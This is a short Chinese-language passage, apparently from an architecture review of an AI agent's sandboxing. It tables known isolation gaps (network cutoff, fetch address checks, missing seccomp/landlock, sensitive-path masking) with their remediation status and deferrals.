| shell 沙箱断网无 opt-in | 沙箱一刀切断网，联网命令「弹了审批也必失败」，没有受控网络通道 | managed network：受控代理按需放行网络访问 |
| fetch 访问范围 | 已检查字面 IP、域名解析结果及重定向目标 | 2026-12-15 已加入网段限制。解析失败与连接时的目标一致性仍需完善 |
| 沙箱未做 seccomp / landlock | 只有 bwrap（mount + user + network namespace），无 syscall 过滤 | seccomp + landlock 纵深防御 |
| Shell 敏感路径 | bwrap 两档沙箱使用 `DEFAULT_DENY_READ_PATHS` 遮挡部分家目录敏感路径 | 2026-12-15 已完成首批遮挡。文件工具和 MCP 的权限另行评估 |

> 受控联网与 seccomp/landlock 继续暂缓。当前建议优先处理可能丢失数据或产生未预期操作的问题，详见[评审 v2 §2.1](architecture-review.md)。
